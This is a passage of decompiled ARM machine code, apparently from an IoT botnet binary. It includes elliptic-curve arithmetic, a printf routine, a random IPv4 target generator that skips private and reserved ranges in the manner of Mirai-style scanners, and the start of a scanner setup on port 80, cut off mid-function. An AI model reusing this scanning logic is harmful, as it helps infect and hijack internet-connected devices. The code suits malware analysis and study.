// Function: FUN_000128a4 @ 000128a4
// ---------------------------------------------------------

void FUN_000128a4(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined1 auStack_50 [52];
  
  uVar1 = DAT_000129c0;
  FUN_00012084(auStack_50,param_3,param_1,DAT_000129c0);
  FUN_0001230c(auStack_50,auStack_50);
  FUN_000122dc(param_1,param_1,auStack_50);
  FUN_000122dc(param_3,param_3,auStack_50);
  FUN_00012084(param_4,param_4,param_2,uVar1);
  FUN_0001230c(auStack_50,param_4);
  FUN_00012084(auStack_50,auStack_50,param_1,uVar1);
  FUN_00012084(auStack_50,auStack_50,param_3,uVar1);
  FUN_00012084(param_3,param_3,param_1,uVar1);
  FUN_000122dc(param_2,param_2,param_3);
  FUN_00012084(param_3,param_1,auStack_50,uVar1);
  FUN_000122dc(param_4,param_4,param_3);
  FUN_00012084(param_4,param_4,param_2,uVar1);
  FUN_00011930(param_3,auStack_50);
  return;
}

// ---------------------------------------------------------
// Function: FUN_000129c4 @ 000129c4
// ---------------------------------------------------------

void FUN_000129c4(int param_1,int param_2)

{
  byte bVar1;
  byte bVar2;
  byte bVar3;
  byte bVar4;
  uint *puVar5;
  int iVar6;
  
  iVar6 = 0;
  do {
    bVar1 = *(byte *)(param_2 + 0x28);
    bVar2 = *(byte *)(param_2 + 0x29);
    bVar3 = *(byte *)(param_2 + 0x2a);
    bVar4 = *(byte *)(param_2 + 0x2b);
    puVar5 = (uint *)(param_1 + iVar6);
    iVar6 = iVar6 + 8;
    *puVar5 = (uint)*(byte *)(param_2 + 0x2f) | (uint)*(byte *)(param_2 + 0x2c) << 0x18 |
              (uint)*(byte *)(param_2 + 0x2d) << 0x10 | (uint)*(byte *)(param_2 + 0x2e) << 8;
    puVar5[1] = (uint)bVar1 << 0x18 | (uint)bVar2 << 0x10 | (uint)bVar3 << 8 | (uint)bVar4;
    param_2 = param_2 + -8;
  } while (iVar6 != 0x30);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00012ab8 @ 00012ab8
// ---------------------------------------------------------

void FUN_00012ab8(undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  longlong lVar5;
  undefined8 uVar6;
  undefined1 auStack_e8 [44];
  uint local_bc;
  int local_b8 [12];
  undefined1 auStack_88 [48];
  undefined1 auStack_58 [52];
  
  uVar2 = FUN_000118b0(param_4);
  FUN_00011e48(auStack_88,param_2,param_3);
  iVar3 = FUN_000118b0(auStack_58);
  if (iVar3 == 0) {
    uVar4 = FUN_000118b0(auStack_88);
  }
  else {
    uVar4 = iVar3 + 0x180;
  }
  if (uVar2 <= uVar4) {
    FUN_00011800(auStack_e8);
    FUN_00011800(local_b8);
    uVar1 = uVar4 - uVar2 >> 6;
    if ((uVar4 - uVar2 & 0x3f) == 0) {
      FUN_00011930(auStack_e8 + uVar1 * 8,param_4);
    }
    else {
      uVar6 = FUN_000119e0(auStack_e8 + uVar1 * 8,param_4);
      local_b8[uVar1 * 2] = (int)uVar6;
      local_b8[uVar1 * 2 + 1] = (int)((ulonglong)uVar6 >> 0x20);
    }
    FUN_00011800(param_1);
    *param_1 = 1;
    param_1[1] = 0;
    while ((0x180 < uVar4 || (iVar3 = FUN_0001196c(auStack_e8,param_4), -1 < iVar3))) {
      iVar3 = FUN_0001196c(local_b8,auStack_58);
      if ((iVar3 < 0) || ((iVar3 == 0 && (iVar3 = FUN_0001196c(auStack_e8,auStack_88), iVar3 < 1))))
      {
        lVar5 = FUN_00011b88(auStack_88,auStack_88,auStack_e8);
        if (lVar5 != 0) {
          FUN_00011b88(auStack_58,auStack_58,param_1);
        }
        FUN_00011b88(auStack_58,auStack_58,local_b8);
      }
      iVar3 = local_b8[0];
      FUN_00011a88(local_b8);
      FUN_00011a88(auStack_e8);
      local_bc = local_bc | iVar3 << 0x1f;
      uVar4 = uVar4 - 1;
    }
  }
  FUN_00011930(param_1,auStack_88);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00012c74 @ 00012c74
// ---------------------------------------------------------

int FUN_00012c74(byte *param_1,undefined4 param_2,int param_3)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  longlong lVar5;
  undefined8 uVar6;
  undefined1 auStack_3a0 [48];
  undefined1 auStack_370 [48];
  undefined1 auStack_340 [48];
  uint local_310 [13];
  byte local_2d9 [49];
  undefined4 local_2a8;
  undefined4 local_2a4;
  undefined4 local_2a0;
  undefined4 local_29c;
  undefined4 local_298;
  undefined4 local_294;
  undefined4 local_290;
  undefined4 local_28c;
  undefined4 local_288;
  undefined4 local_284;
  undefined4 local_280;
  undefined4 local_27c;
  undefined4 local_278;
  undefined4 local_274;
  undefined4 local_270;
  undefined4 local_26c;
  undefined4 local_268;
  undefined4 local_264;
  undefined4 local_260;
  undefined4 local_25c;
  undefined4 local_258;
  undefined4 local_254;
  undefined4 local_250;
  undefined4 local_24c;
  undefined4 local_248;
  undefined4 local_244;
  undefined4 local_240;
  undefined4 local_23c;
  undefined4 local_238;
  undefined4 local_234;
  undefined4 local_230;
  undefined4 local_22c;
  undefined4 local_228;
  undefined4 local_224;
  undefined4 local_220;
  undefined4 local_21c;
  undefined1 auStack_218 [48];
  undefined1 auStack_1e8 [48];
  undefined1 auStack_1b8 [48];
  undefined1 auStack_188 [48];
  undefined1 auStack_158 [48];
  undefined1 auStack_128 [48];
  undefined1 auStack_f8 [44];
  uint local_cc;
  undefined4 local_c8;
  undefined4 local_c4;
  undefined1 auStack_98 [48];
  undefined1 auStack_68 [48];
  int local_38 [2];
  undefined1 *local_30;
  undefined1 *local_2c;
  
  local_2d9[0] = *param_1;
  local_248 = 3;
  local_244 = 0;
  local_21c = 0;
  local_240 = 0;
  local_23c = 0;
  local_238 = 0;
  local_234 = 0;
  local_230 = 0;
  local_22c = 0;
  local_228 = 0;
  local_224 = 0;
  local_220 = 0;
  iVar3 = 1;
  do {
    local_2d9[iVar3] = param_1[iVar3];
    iVar3 = iVar3 + 1;
  } while (iVar3 != 0x31);
  if ((local_2d9[8] != '\b' && local_2d9[8] != '\x10') && (local_2d9[8] != -0x3c)) {
    local_2d9[0x1c] = local_2d9[0x1c] + '\x01';
  }
  local_2d9[0x12] = local_2d9[0x12] + '\x01';
  FUN_000129c4(auStack_340,local_2d9 + 1);
  FUN_0001230c(local_310,auStack_340);
  FUN_00012084(local_310,local_310,&local_248,DAT_00013384);
  FUN_000122dc(local_310,local_310,auStack_340);
  FUN_00012030(local_310,local_310,DAT_00013388,DAT_00013384);
  local_24c = 0;
  local_278 = 1;
  local_274 = 0;
  local_2a0 = 0;
  local_29c = 0;
  local_298 = 0;
  local_294 = 0;
  local_290 = 0;
  local_28c = 0;
  local_288 = 0;
  local_284 = 0;
  local_280 = 0;
  local_27c = 0;
  local_2a8 = 1;
  local_2a4 = 0;
  local_270 = 0;
  local_26c = 0;
  local_268 = 0;
  local_264 = 0;
  local_260 = 0;
  local_25c = 0;
  local_258 = 0;
  local_254 = 0;
  local_250 = 0;
  FUN_00011ad4(&local_2a8,DAT_00013384,&local_2a8);
  iVar3 = FUN_000118b0(&local_2a8);
  uVar4 = iVar3 - 1;
  if (1 < uVar4) {
    do {
      while( true ) {
        FUN_0001230c(&local_278,&local_278);
        lVar5 = FUN_0001186c(&local_2a8,uVar4);
        uVar4 = uVar4 - 1;
        if (lVar5 == 0) break;
        FUN_000122dc(&local_278,&local_278,local_310);
        if (uVar4 == 1) goto LAB_00012e60;
      }
    } while (uVar4 != 1);
  }
LAB_00012e60:
  FUN_00011930(local_310,&local_278);
  if ((local_310[0] & 1) != (*param_1 & 1)) {
    FUN_00011b88(local_310,DAT_00013384,local_310);
  }
  FUN_000129c4(auStack_1e8,param_3);
  FUN_000129c4(auStack_218,param_3 + 0x30);
  iVar3 = FUN_00011838(auStack_1e8);
  if ((((iVar3 == 0) && (iVar3 = FUN_00011838(auStack_218), iVar3 == 0)) &&
      (iVar1 = FUN_0001196c(DAT_0001338c,auStack_1e8), iVar1 == 1)) &&
     (iVar1 = FUN_0001196c(DAT_0001338c,auStack_218), iVar1 == 1)) {
    FUN_000125e0(&local_c8,auStack_218,DAT_0001338c);
    FUN_000129c4(auStack_68,param_2);
    FUN_00012ab8(auStack_68,auStack_68,&local_c8,DAT_0001338c,param_2,iVar3);
    FUN_00012ab8(auStack_98,auStack_1e8,&local_c8,DAT_0001338c);
    iVar1 = DAT_00013390;
    FUN_00011930(auStack_3a0,auStack_340);
    FUN_00011930(auStack_370,local_310);
    FUN_00011930(auStack_158,iVar1);
    FUN_00011930(auStack_188,iVar1 + 0x30);
    FUN_00012084(&local_c8,auStack_3a0,auStack_158,DAT_00013384);
    FUN_000128a4(auStack_158,auStack_188,auStack_3a0,auStack_370);
    FUN_000125e0(&local_c8,&local_c8,DAT_00013384);
    FUN_00012844(auStack_3a0,auStack_370,&local_c8);
    local_38[1] = iVar1;
    local_38[0] = iVar3;
    local_30 = auStack_340;
    local_2c = auStack_3a0;
    uVar2 = FUN_000118b0(auStack_68);
    uVar4 = FUN_000118b0(auStack_98);
    if (uVar4 < uVar2) {
      uVar4 = uVar2;
    }
    lVar5 = FUN_0001186c(auStack_68,uVar4 - 1);
    uVar6 = FUN_0001186c(auStack_98,uVar4 - 1);
    uVar2 = (uint)uVar6 | (uint)((ulonglong)uVar6 >> 0x20);
    if (uVar2 != 0) {
      uVar2 = 2;
    }
    iVar3 = local_38[uVar2 | lVar5 != 0];
    FUN_00011930(auStack_f8,iVar3);
    FUN_00011930(auStack_128,iVar3 + 0x30);
    FUN_00011800(&local_c8);
    local_c8 = 1;
    local_c4 = 0;
    for (iVar3 = uVar4 - 2; -1 < iVar3; iVar3 = iVar3 + -1) {
      iVar1 = FUN_00011838(&local_c8);
      if (iVar1 == 0) {
        FUN_0001230c(&local_278,auStack_128);
        FUN_000122dc(&local_2a8,auStack_f8,&local_278);
        FUN_0001230c(&local_278,&local_278);
        FUN_000122dc(auStack_128,auStack_128,&local_c8);
        FUN_0001230c(&local_c8,&local_c8);
        FUN_00012030(auStack_f8,auStack_f8,&local_c8,DAT_00013384);
        FUN_00012030(&local_c8,&local_c8,&local_c8,DAT_00013384);
        FUN_00012084(&local_c8,auStack_f8,&local_c8,DAT_00013384);
        FUN_000122dc(auStack_f8,auStack_f8,&local_c8);
        FUN_00012030(&local_c8,auStack_f8,auStack_f8,DAT_00013384);
        FUN_00012030(auStack_f8,auStack_f8,&local_c8,DAT_00013384);
        lVar5 = FUN_0001186c(auStack_f8,0);
        if (lVar5 == 0) {
          FUN_00011a88(auStack_f8);
        }
        else {
          iVar1 = FUN_00011ad4(auStack_f8,auStack_f8,DAT_00013384);
          FUN_00011a88(auStack_f8);
          local_cc = local_cc | iVar1 << 0x1f;
        }
        FUN_0001230c(&local_c8,auStack_f8);
        FUN_00012084(&local_c8,&local_c8,&local_2a8,DAT_00013384);
        FUN_00012084(&local_c8,&local_c8,&local_2a8,DAT_00013384);
        FUN_00012084(&local_2a8,&local_2a8,&local_c8,DAT_00013384);
        FUN_000122dc(auStack_f8,auStack_f8,&local_2a8);
        FUN_00012084(&local_278,auStack_f8,&local_278,DAT_00013384);
        FUN_00011930(auStack_f8,&local_c8);
        FUN_00011930(&local_c8,auStack_128);
        FUN_00011930(auStack_128,&local_278);
      }
      lVar5 = FUN_0001186c(auStack_68,iVar3);
      uVar6 = FUN_0001186c(auStack_98,iVar3);
      uVar4 = (uint)uVar6 | (uint)((ulonglong)uVar6 >> 0x20);
      if (uVar4 != 0) {
        uVar4 = 2;
      }
      iVar1 = local_38[uVar4 | lVar5 != 0];
      if (iVar1 != 0) {
        FUN_00011930(auStack_158,iVar1);
        FUN_00011930(auStack_188,iVar1 + 0x30);
        FUN_00012844(auStack_158,auStack_188,&local_c8);
        FUN_00012084(auStack_1b8,auStack_f8,auStack_158,DAT_00013384);
        FUN_000128a4(auStack_158,auStack_188,auStack_f8,auStack_128);
        FUN_000122dc(&local_c8,&local_c8,auStack_1b8);
      }
    }
    FUN_000125e0(&local_c8,&local_c8,DAT_00013384);
    FUN_00012844(auStack_f8,auStack_128,&local_c8);
    iVar3 = FUN_0001196c(DAT_0001338c,auStack_f8);
    if (iVar3 != 1) {
      FUN_00011b88(auStack_f8,auStack_f8,DAT_0001338c);
    }
    uVar4 = FUN_0001196c(auStack_f8,auStack_1e8);
    iVar3 = 1 - uVar4;
    if (1 < uVar4) {
      iVar3 = 0;
    }
  }
  else {
    iVar3 = 0;
  }
  return iVar3;
}

// ---------------------------------------------------------
// Function: FUN_00013394 @ 00013394
// ---------------------------------------------------------

bool FUN_00013394(void)

{
  bool bVar1;
  char local_4;
  char cStack_3;
  char cStack_2;
  char cStack_1;
  
  local_4 = (char)DAT_000133e4;
  if (((local_4 == 'x') && (cStack_3 = (char)((uint)DAT_000133e4 >> 8), cStack_3 == 'V')) &&
     (cStack_2 = (char)((uint)DAT_000133e4 >> 0x10), cStack_2 == '4')) {
    cStack_1 = (char)((uint)DAT_000133e4 >> 0x18);
    bVar1 = cStack_1 == '\x12';
  }
  else {
    bVar1 = false;
  }
  return bVar1;
}

// ---------------------------------------------------------
// Function: FUN_000133e8 @ 000133e8
// ---------------------------------------------------------

int FUN_000133e8(char *param_1,char *param_2)

{
  char *pcVar1;
  char *pcVar2;
  int iVar3;
  char cVar4;
  char cVar5;
  
  cVar5 = *param_1;
  if (cVar5 != '\0') {
    iVar3 = 0;
    do {
      iVar3 = iVar3 + 1;
      cVar4 = *param_2;
      pcVar1 = param_1;
      pcVar2 = param_2;
      if (cVar5 == *param_2) {
        while( true ) {
          if (cVar5 == '\0') {
            return iVar3;
          }
          cVar5 = pcVar2[1];
          cVar4 = cVar5;
          if (pcVar1[1] != cVar5) break;
          pcVar1 = pcVar1 + 1;
          pcVar2 = pcVar2 + 1;
        }
      }
      if (cVar4 == '\0') {
        return iVar3;
      }
      param_1 = param_1 + 1;
      cVar5 = *param_1;
    } while (cVar5 != '\0');
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00013470 @ 00013470
// ---------------------------------------------------------

int FUN_00013470(char *param_1,char *param_2)

{
  char *pcVar1;
  char *pcVar2;
  char cVar3;
  char cVar4;
  int iVar5;
  
  cVar4 = *param_1;
  if (cVar4 == '\0') {
    iVar5 = 0;
  }
  else {
    iVar5 = 0;
    do {
      cVar3 = *param_2;
      pcVar1 = param_1;
      pcVar2 = param_2;
      if (cVar4 == *param_2) {
        while (cVar4 != '\0') {
          cVar4 = pcVar2[1];
          cVar3 = cVar4;
          if (pcVar1[1] != cVar4) goto LAB_000134c8;
          pcVar1 = pcVar1 + 1;
          pcVar2 = pcVar2 + 1;
        }
LAB_000134e8:
        iVar5 = iVar5 + 1;
      }
      else {
LAB_000134c8:
        if (cVar3 == '\0') goto LAB_000134e8;
      }
      param_1 = param_1 + 1;
      cVar4 = *param_1;
    } while (cVar4 != '\0');
  }
  return iVar5;
}

// ---------------------------------------------------------
// Function: FUN_00013500 @ 00013500
// ---------------------------------------------------------

void FUN_00013500(uint param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  
  uVar3 = param_1 >> 8 & 0xff;
  uVar2 = param_1 >> 0x10 & 0xff;
  iVar1 = FUN_00013394();
  if (iVar1 == 0) {
    FUN_00029a24(param_2,DAT_00013578,param_1 >> 0x18,uVar2,uVar3,param_1 & 0xff);
  }
  else {
    FUN_00029a24(param_2,DAT_00013578,param_1 & 0xff,uVar3,uVar2,param_1 >> 0x18);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001357c @ 0001357c
// ---------------------------------------------------------

undefined4 FUN_0001357c(undefined4 param_1,int param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
  } while (*(int *)(param_2 + iVar3 * 4) != 0);
  iVar2 = 0;
  do {
    iVar1 = FUN_0002d080(param_1,*(undefined4 *)(param_2 + iVar2 * 4));
    iVar2 = iVar2 + 1;
    if (iVar1 != 0) {
      return 1;
    }
  } while (iVar2 != iVar3);
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_000135d8 @ 000135d8
// ---------------------------------------------------------

void FUN_000135d8(int *param_1,undefined4 param_2)

{
  undefined4 local_c [2];
  
  if (param_1 == (int *)0x0) {
    local_c[0] = param_2;
    FUN_00032920(1,local_c,1);
  }
  else {
    *(char *)*param_1 = (char)param_2;
    *param_1 = *param_1 + 1;
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00013620 @ 00013620
// ---------------------------------------------------------

int FUN_00013620(undefined4 param_1,char *param_2,int param_3,uint param_4)

{
  char cVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  
  if (param_3 < 1) {
LAB_000136e4:
    uVar4 = 0x20;
  }
  else {
    if (*param_2 == '\0') {
      iVar2 = 0;
LAB_00013720:
      param_3 = param_3 - iVar2;
      if ((param_4 & 2) == 0) goto LAB_000136e4;
    }
    else {
      iVar2 = 0;
      do {
        iVar2 = iVar2 + 1;
      } while (param_2[iVar2] != '\0');
      if (iVar2 < param_3) goto LAB_00013720;
      param_3 = 0;
      if ((param_4 & 2) == 0) goto LAB_000136e4;
      param_3 = 0;
    }
    uVar4 = 0x30;
  }
  if (((param_4 & 1) == 0) && (iVar2 = param_3, 0 < param_3)) {
    do {
      FUN_000135d8(param_1,uVar4);
      iVar2 = iVar2 + -1;
    } while (iVar2 != 0);
    cVar1 = *param_2;
    iVar2 = param_3;
    param_3 = 0;
  }
  else {
    cVar1 = *param_2;
    iVar2 = 0;
  }
  while (cVar1 != '\0') {
    FUN_000135d8(param_1);
    param_2 = param_2 + 1;
    iVar2 = iVar2 + 1;
    cVar1 = *param_2;
  }
  iVar3 = param_3;
  if (0 < param_3) {
    do {
      FUN_000135d8(param_1,uVar4);
      iVar3 = iVar3 + -1;
    } while (iVar3 != 0);
    iVar2 = iVar2 + param_3;
  }
  return iVar2;
}

// ---------------------------------------------------------
// Function: FUN_00013734 @ 00013734
// ---------------------------------------------------------

int FUN_00013734(undefined4 param_1,int param_2,int param_3,int param_4,int param_5,uint param_6,
                int param_7)

{
  int extraout_r1;
  int iVar1;
  int iVar2;
  char *pcVar3;
  bool bVar4;
  undefined1 local_34;
  undefined1 local_33;
  char local_2a [6];
  
  if (param_2 == 0) {
    local_34 = 0x30;
    local_33 = 0;
    iVar1 = FUN_00013620(param_1,&local_34,param_5,param_6);
  }
  else {
    if (param_4 != 0) {
      param_4 = 1;
    }
    if (param_3 != 10) {
      param_4 = 0;
    }
    if ((param_4 == 0) || (-1 < param_2)) {
      bVar4 = false;
    }
    else {
      param_2 = -param_2;
      bVar4 = true;
    }
    local_2a[1] = 0;
    if (param_2 == 0) {
      pcVar3 = local_2a + 1;
    }
    else {
      pcVar3 = local_2a + 1;
      do {
        FUN_00028198(param_2,param_3);
        iVar1 = extraout_r1;
        if (9 < extraout_r1) {
          iVar1 = extraout_r1 + param_7 + -0x3a;
        }
        pcVar3 = pcVar3 + -1;
        *pcVar3 = (char)iVar1 + '0';
        param_2 = FUN_0002809c(param_2,param_3);
      } while (param_2 != 0);
    }
    if (bVar4) {
      if ((param_5 == 0) || ((param_6 & 2) == 0)) {
        pcVar3 = pcVar3 + -1;
        *pcVar3 = '-';
        iVar2 = 0;
      }
      else {
        FUN_000135d8(param_1,0x2d);
        param_5 = param_5 + -1;
        iVar2 = 1;
      }
    }
    else {
      iVar2 = 0;
    }
    iVar1 = FUN_00013620(param_1,pcVar3,param_5,param_6);
    iVar1 = iVar1 + iVar2;
  }
  return iVar1;
}

// ---------------------------------------------------------
// Function: FUN_00013860 @ 00013860
// ---------------------------------------------------------

int FUN_00013860(undefined4 *param_1,byte *param_2,int *param_3)

{
  uint uVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  byte *pbVar5;
  int iVar6;
  int iVar7;
  byte bVar8;
  int *local_24;
  undefined1 local_1a;
  undefined1 local_19;
  
  bVar8 = *param_2;
  if (bVar8 == 0) {
    iVar7 = 0;
  }
  else {
    iVar7 = 0;
    local_24 = param_3;
    do {
      pbVar5 = param_2;
      if (bVar8 == 0x25) {
        pbVar5 = param_2 + 1;
        uVar1 = (uint)*pbVar5;
        if (uVar1 == 0) break;
        if (uVar1 == 0x25) goto LAB_00013964;
        bVar8 = uVar1 == 0x2d;
        if ((bool)bVar8) {
          pbVar5 = param_2 + 2;
          uVar1 = (uint)*pbVar5;
        }
        while (uVar1 == 0x30) {
          pbVar5 = pbVar5 + 1;
          bVar8 = bVar8 | 2;
          uVar1 = (uint)*pbVar5;
        }
        if ((uVar1 - 0x30 & 0xff) < 10) {
          iVar6 = 0;
          do {
            iVar6 = iVar6 * 10 + uVar1;
            pbVar5 = pbVar5 + 1;
            uVar1 = (uint)*pbVar5;
            iVar6 = iVar6 + -0x30;
          } while (uVar1 - 0x30 < 10);
        }
        else {
          iVar6 = 0;
        }
        if (uVar1 == 0x73) {
          iVar2 = DAT_00013a74;
          if (*local_24 != 0) {
            iVar2 = *local_24;
          }
          iVar6 = FUN_00013620(param_1,iVar2,iVar6,bVar8);
          iVar7 = iVar7 + iVar6;
          local_24 = local_24 + 1;
          goto LAB_00013938;
        }
        if (uVar1 == 100) {
          iVar2 = *local_24;
          uVar3 = 10;
          uVar4 = 1;
LAB_000139bc:
          iVar6 = FUN_00013734(param_1,iVar2,uVar3,uVar4,iVar6,bVar8,0x61);
          iVar7 = iVar7 + iVar6;
          local_24 = local_24 + 1;
        }
        else {
          if (uVar1 == 0x78) {
            iVar2 = *local_24;
            uVar3 = 0x10;
            uVar4 = 0;
            goto LAB_000139bc;
          }
          if (uVar1 == 0x58) {
            iVar6 = FUN_00013734(param_1,*local_24,0x10,0,iVar6,bVar8,0x41);
            iVar7 = iVar7 + iVar6;
            local_24 = local_24 + 1;
          }
          else {
            if (uVar1 == 0x75) {
              iVar2 = *local_24;
              uVar3 = 10;
              uVar4 = 0;
              goto LAB_000139bc;
            }
            if (uVar1 == 99) {
              local_1a = (undefined1)*local_24;
              local_19 = 0;
              iVar6 = FUN_00013620(param_1,&local_1a,iVar6,bVar8);
              iVar7 = iVar7 + iVar6;
              local_24 = local_24 + 1;
            }
          }
        }
      }
      else {
LAB_00013964:
        FUN_000135d8(param_1);
        iVar7 = iVar7 + 1;
      }
LAB_00013938:
      param_2 = pbVar5 + 1;
      bVar8 = *param_2;
    } while (bVar8 != 0);
  }
  if (param_1 != (undefined4 *)0x0) {
    *(undefined1 *)*param_1 = 0;
  }
  return iVar7;
}

// ---------------------------------------------------------
// Function: FUN_00013a78 @ 00013a78
// ---------------------------------------------------------

void FUN_00013a78(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 local_1c [2];
  undefined4 *local_14;
  undefined4 uStack_8;
  undefined4 uStack_4;
  
  local_14 = &uStack_8;
  local_1c[0] = param_1;
  uStack_8 = param_3;
  uStack_4 = param_4;
  FUN_00013860(local_1c,param_2,local_14);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00013ab0 @ 00013ab0
// ---------------------------------------------------------

uint FUN_00013ab0(void)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  bool bVar5;
  undefined1 auStack_28 [20];
  
  do {
    do {
      do {
        do {
          uVar1 = FUN_000207f0();
          uVar2 = uVar1 & 0xff;
          uVar3 = uVar1 >> 8 & 0xff;
          uVar4 = uVar1 >> 0x10 & 0xff;
        } while (uVar2 == 0 || uVar2 == 0x7f);
      } while (uVar2 == 3);
      bVar5 = 0x37 < uVar2;
      if (uVar2 != 0x38) {
        bVar5 = uVar2 != 0xf;
      }
    } while ((((((!bVar5 || (uVar2 == 0x38 || uVar2 == 0x10)) || (uVar2 == 10)) ||
               (uVar2 == 0xc0 && uVar3 == 0xa8)) ||
              (((0xf < uVar3 && uVar2 == 0xac && (uVar3 < 0x20)) ||
               ((0x3f < uVar3 && uVar2 == 100 && (uVar3 < 0x7f)))))) ||
             (uVar2 == 0xa9 && uVar3 == 0xff)) ||
            (((0x11 < uVar3 && uVar2 == 0xc6 && (uVar3 < 0x14)) || (0xdf < uVar2))));
    bVar5 = 10 < uVar2;
    if (uVar2 != 0xb) {
      bVar5 = uVar2 != 6;
    }
  } while (((((!bVar5 || (uVar2 == 0xb || uVar2 == 7)) || (uVar2 == 0x16 || uVar2 == 0x15)) ||
            (uVar2 == 0x1c || uVar2 == 0x1a)) ||
           ((uVar2 == 0x1e || uVar2 == 0x1d || (uVar2 == 0x37 || uVar2 == 0x21)))) ||
          (uVar2 == 0xd7 || uVar2 == 0xd6));
  FUN_00013a78(auStack_28,DAT_00013c28,uVar2,uVar3,uVar4,uVar1 >> 0x18);
  return uVar2 | (uVar3 << 0x10) >> 8 | uVar4 << 0x10 | (uVar1 >> 0x18) << 0x18;
}

// ---------------------------------------------------------
// Function: FUN_00013c2c @ 00013c2c
// ---------------------------------------------------------

undefined4 FUN_00013c2c(uint param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  int iVar2;
  uint local_a0 [32];
  undefined4 local_20;
  undefined4 local_1c;
  
  local_a0[0] = 0;
  local_20 = 0;
  iVar2 = 4;
  do {
    *(undefined4 *)(iVar2 + (int)local_a0) = 0;
    iVar2 = iVar2 + 4;
  } while (iVar2 != 0x80);
  local_a0[param_1 >> 5] = local_a0[param_1 >> 5] | 1 << (param_1 & 0x1f);
  local_1c = param_2;
  iVar2 = FUN_00028988(param_1 + 1,local_a0,0,0,&local_20);
  if (iVar2 < 1) {
    uVar1 = 0;
  }
  else {
    uVar1 = FUN_0002f2a8(param_1,param_3,param_4,0);
  }
  return uVar1;
}

// ---------------------------------------------------------
// Function: FUN_00013cd8 @ 00013cd8
// ---------------------------------------------------------

int FUN_00013cd8(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                undefined4 param_5)

{
  int iVar1;
  
  FUN_0002c8a0(param_3,0,param_4);
  FUN_00013c2c(param_1,param_2,param_3,param_4);
  iVar1 = FUN_0001357c(param_3,param_5);
  if (iVar1 != 0) {
    iVar1 = 1;
  }
  return iVar1;
}

// ---------------------------------------------------------
// Function: FUN_00013d34 @ 00013d34
// ---------------------------------------------------------

void FUN_00013d34(undefined4 *param_1,int param_2)

{
  if (param_2 == 0) {
    FUN_00032800(*param_1);
  }
  *(char *)(param_1 + 3) = (char)param_2;
  param_1[7] = 0;
  FUN_0002c8a0(param_1[9],0,0x400);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00013d70 @ 00013d70
// ---------------------------------------------------------

void FUN_00013d70(int param_1)

{
  FUN_00013d34(param_1,0);
  *(undefined1 *)(param_1 + 0xd) = 1;
  return;
}

// ---------------------------------------------------------
// Function: FUN_00014f14 @ 00014f14
// ---------------------------------------------------------

void FUN_00014f14(undefined4 param_1)

{
  byte bVar1;
  byte bVar2;
  byte bVar3;
  longlong lVar4;
  int *piVar5;
  uint *puVar6;
  int iVar7;
  undefined4 uVar8;
  uint uVar9;
  uint uVar10;
  int *piVar11;
  uint *puVar12;
  undefined1 *puVar13;
  undefined4 uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  uint uVar18;
  uint uVar19;
  int iVar20;
  uint *puVar21;
  uint auStack_538 [2];
  uint *local_530 [3];
  int local_524;
  int local_520;
  int local_51c;
  uint auStack_518 [256];
  uint local_118 [32];
  undefined1 auStack_96 [34];
  undefined4 local_74;
  undefined4 local_70;
  undefined4 local_6c;
  undefined4 local_68;
  undefined4 local_64;
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined2 local_54;
  ushort local_52;
  uint local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined1 auStack_3c [4];
  int local_38;
  undefined4 local_34 [5];
  
  *DAT_00014f90 = param_1;
  iVar17 = FUN_00031a98(0x54);
  if (iVar17 == 1) {
    iVar17 = 0x8c;
  }
  else if (iVar17 < 2) {
    iVar17 = 999999;
  }
  else {
    iVar17 = 300;
  }
  uVar18 = FUN_00028b7c(0);
  uVar19 = FUN_00032570();
  iVar20 = FUN_000285b8();
  FUN_000311bc((uVar19 ^ uVar18) + iVar20);
  uVar18 = FUN_00028b7c(0);
  uVar19 = FUN_00032570();
  FUN_000209dc(uVar19 ^ uVar18);
  local_530[1] = (uint *)0x12c;
  iVar20 = FUN_0002858c();
  local_524 = iVar20 + -100;
  if (iVar17 <= iVar20 + -100) {
    local_524 = iVar17;
  }
  FUN_00020974();
  local_54 = 2;
  local_52 = 0x5000;
  local_4c = 0;
  local_48 = 0;
  uVar18 = FUN_0002f808(0x401);
  FUN_0002c8a0(uVar18,0,0x401);
  iVar17 = -(local_524 * 0x28 + 8);
  local_530[2] = (uint *)((int)local_530 + iVar17);
  FUN_0002c8a0(local_530[2],0,local_524 * 5);
  if (0 < local_524) {
    iVar20 = 0;
    puVar12 = local_530[2];
    puVar21 = local_530[2];
    do {
      *puVar21 = 0;
      puVar21[1] = 0;
      puVar21[2] = 0;
      puVar21[3] = 0;
      puVar21[4] = 0;
      puVar21[5] = 0;
      puVar21[6] = 0;
      puVar21[7] = 0;
      puVar21[8] = 0;
      iVar20 = iVar20 + 1;
      puVar21[9] = 0;
      puVar21 = puVar21 + 10;
      *(undefined1 *)((int)puVar12 + 0xd) = 1;
      puVar12[9] = uVar18;
      puVar12 = puVar12 + 10;
    } while (iVar20 != local_524);
  }
  *DAT_00014e70 = 0;
  *DAT_00014e78 = DAT_00014e74;
  iVar20 = 4;
  do {
